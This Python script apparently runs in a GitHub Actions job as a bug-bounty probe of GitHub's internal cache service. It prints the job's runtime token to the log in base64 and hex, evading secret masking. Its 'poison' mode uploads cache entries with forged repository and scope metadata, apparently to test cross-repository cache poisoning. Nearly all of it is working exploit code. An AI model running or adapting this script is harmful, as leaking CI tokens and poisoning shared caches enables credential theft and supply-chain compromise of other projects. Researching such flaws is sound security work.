import os, json, base64, hashlib, urllib.request, urllib.error

TARGET = 'https://actions-results-receiver-production.githubapp.com'

def b64d(s):
    s = s + '=' * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))

tok = os.environ.get('ACTIONS_RUNTIME_TOKEN', '')
print("HAS_TOKEN", bool(tok), "LEN", len(tok))
payload = {}
if tok:
    parts = tok.split('.')
    payload = b64d(parts[1])
    print("JWT_PAYLOAD", json.dumps(payload))
    print("SCP", payload.get('scp', ''))
    print("TOKEN_B64", base64.b64encode(tok.encode()).decode())
    print("TOKEN_HEX", tok.encode().hex())
    print("TOKEN_SHA256", hashlib.sha256(tok.encode()).hexdigest())

MODE = os.environ.get('MODE', 'probe')
BASE_SEL = os.environ.get('BASE', 'env')
KEY = os.environ.get('CACHE_KEY', 'bbtest-key')
VERSION = os.environ.get('CACHE_VERSION', 'v1')
CANARY = os.environ.get('CANARY', 'bbtest-canary').encode()
ENV_RESULTS = os.environ.get('ACTIONS_RESULTS_URL', '').rstrip('/')
META_REPO = os.environ.get('META_REPO', '1520602382')
META_SCOPE = os.environ.get('META_SCOPE', 'refs/heads/main')
META_PERM = os.environ.get('META_PERM', '3')
CTL_KEY = os.environ.get('CTL_KEY', KEY + '-ctl')
print("MODE", MODE, "BASE_SEL", BASE_SEL, "KEY", KEY, "VERSION", VERSION,
      "ENV_RESULTS", ENV_RESULTS, "CTL_KEY", CTL_KEY,
      "SHA256_CANARY", hashlib.sha256(CANARY).hexdigest(), "LEN_CANARY", len(CANARY))
print("GITHUB_RUN_ID", os.environ.get('GITHUB_RUN_ID'), "GITHUB_JOB", os.environ.get('GITHUB_JOB'),
      "REPO", os.environ.get('GITHUB_REPOSITORY'), "REF", os.environ.get('GITHUB_REF'),
      "REPOSITORY_ID", payload.get('repository_id'))

def twirp(base, method, body):
    url = base.rstrip('/') + '/twirp/github.actions.results.api.v1.CacheService/' + method
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method='POST', headers={
        'Authorization': 'Bearer ' + tok,
        'Content-Type': 'application/json',
    })
    try:
        with urllib.request.urlopen(req, timeout=90) as r:
            txt = r.read().decode(errors='replace')
            print("TWIRP", base, method, r.status, txt)
            return r.status, txt
    except urllib.error.HTTPError as e:
        txt = e.read().decode(errors='replace')
        print("TWIRP", base, method, e.code, txt)
        return e.code, txt
    except Exception as e:
        print("TWIRP", base, method, "EXC", repr(e))
        return 0, ''

def http_get(url):
    req = urllib.request.Request(url, method='GET')
    try:
        with urllib.request.urlopen(req, timeout=120) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def upload(url):
    put = urllib.request.Request(url, data=CANARY, method='PUT', headers={
        'x-ms-blob-type': 'BlockBlob',
        'x-ms-version': '2020-10-02',
        'Content-Type': 'application/octet-stream',
    })
    try:
        with urllib.request.urlopen(put, timeout=120) as r:
            print("UPLOAD", r.status, r.read().decode(errors='replace')[:200])
            return r.status
    except urllib.error.HTTPError as e:
        print("UPLOAD_ERR", e.code, e.read().decode(errors='replace')[:500])
        return e.code

def seed_flow(base, key, metadata, label):
    print("=== SEED", label, "KEY", key, "META", json.dumps(metadata), "VERSION", VERSION)
    body = {'key': key, 'version': VERSION}
    if metadata is not None:
        body['metadata'] = metadata
    print("REQ_CreateCacheEntry", json.dumps(body))
    st, txt = twirp(base, 'CreateCacheEntry', body)
    print("RESP_CreateCacheEntry", st, txt)
    if st != 200:
        print("SEED_ERROR", label, st, txt)
        return
    j = json.loads(txt)
    url = j.get('signed_upload_url') or j.get('signedUploadUrl')
    print("UPLOAD_URL_LEN", len(url or ''))
    if url:
        upload(url)
    fin = {'key': key, 'version': VERSION, 'size_bytes': str(len(CANARY))}
    if metadata is not None:
        fin['metadata'] = metadata
    print("REQ_FinalizeCacheEntryUpload", json.dumps(fin))
    st2, txt2 = twirp(base, 'FinalizeCacheEntryUpload', fin)
    print("RESP_FinalizeCacheEntryUpload", st2, txt2)

def get_dl_k(base, key, metadata=None):
    body = {'key': key, 'restore_keys': [], 'version': VERSION}
    if metadata is not None:
        body['metadata'] = metadata
    print("REQ_GetCacheEntryDownloadURL", json.dumps(body))
    st, txt = twirp(base, 'GetCacheEntryDownloadURL', body)
    print("RESP_GetCacheEntryDownloadURL", key, st, txt)
    if st == 200:
        j = json.loads(txt)
        print("GET_OK", key, j.get('ok'), "MATCHED_KEY", j.get('matched_key'))
        dl = j.get('signed_download_url') or j.get('signedDownloadUrl')
        if dl:
            gs, gb = http_get(dl)
            print("DOWNLOAD", key, gs, "len", len(gb), "sha256", hashlib.sha256(gb).hexdigest(),
                  "matches_canary", hashlib.sha256(gb).hexdigest() == hashlib.sha256(CANARY).hexdigest(),
                  "body", gb[:200])
    return st

def get_dl(base):
    return get_dl_k(base, KEY)

if tok and ENV_RESULTS:
    bases = [('env', ENV_RESULTS)] if BASE_SEL == 'env' else [('target', TARGET)]
    other = ENV_RESULTS if BASE_SEL != 'env' else TARGET
    main_base = bases[0][1]
    if MODE == 'poison':
        meta = {'repository_id': META_REPO, 'scope': [{'scope': META_SCOPE, 'permission': META_PERM}]}
        print("POISON_PLAN", "KEY", KEY, "CTL_KEY", CTL_KEY, "META", json.dumps(meta),
              "VERSION", VERSION, "CANARY", CANARY.decode(),
              "SHA256_CANARY", hashlib.sha256(CANARY).hexdigest(), "LEN_CANARY", len(CANARY))
        seed_flow(main_base, KEY, meta, 'POISON_WITH_METADATA')
        seed_flow(main_base, CTL_KEY, None, 'CONTROL_NO_METADATA')
        print("=== OWN-TOKEN READBACKS (milinddevops repo 1520638427) ===")
        get_dl_k(main_base, KEY)
        get_dl_k(main_base, KEY, meta)
        get_dl_k(main_base, CTL_KEY)
        print("POISON_MODE_DONE")
    elif MODE in ('seed', 'seedt'):
        st, txt = twirp(main_base, 'CreateCacheEntry', {'key': KEY, 'version': VERSION})
        if st == 200:
            j = json.loads(txt)
            url = j.get('signed_upload_url') or j.get('signedUploadUrl')
            print("UPLOAD_URL_LEN", len(url or ''))
            if url:
                upload(url)
            st2, txt2 = twirp(main_base, 'FinalizeCacheEntryUpload', {'key': KEY, 'version': VERSION, 'size_bytes': str(len(CANARY))})
            print("FINALIZE_STATUS", st2)
        get_dl(main_base)
        print("--- cross-base resolve ---")
        get_dl(other)
    elif MODE in ('read', 'readt'):
        get_dl(main_base)
        print("--- cross-base resolve ---")
        get_dl(other)
    else:
        print("probe mode only")
else:
    print("no token or results url; skipping twirp")
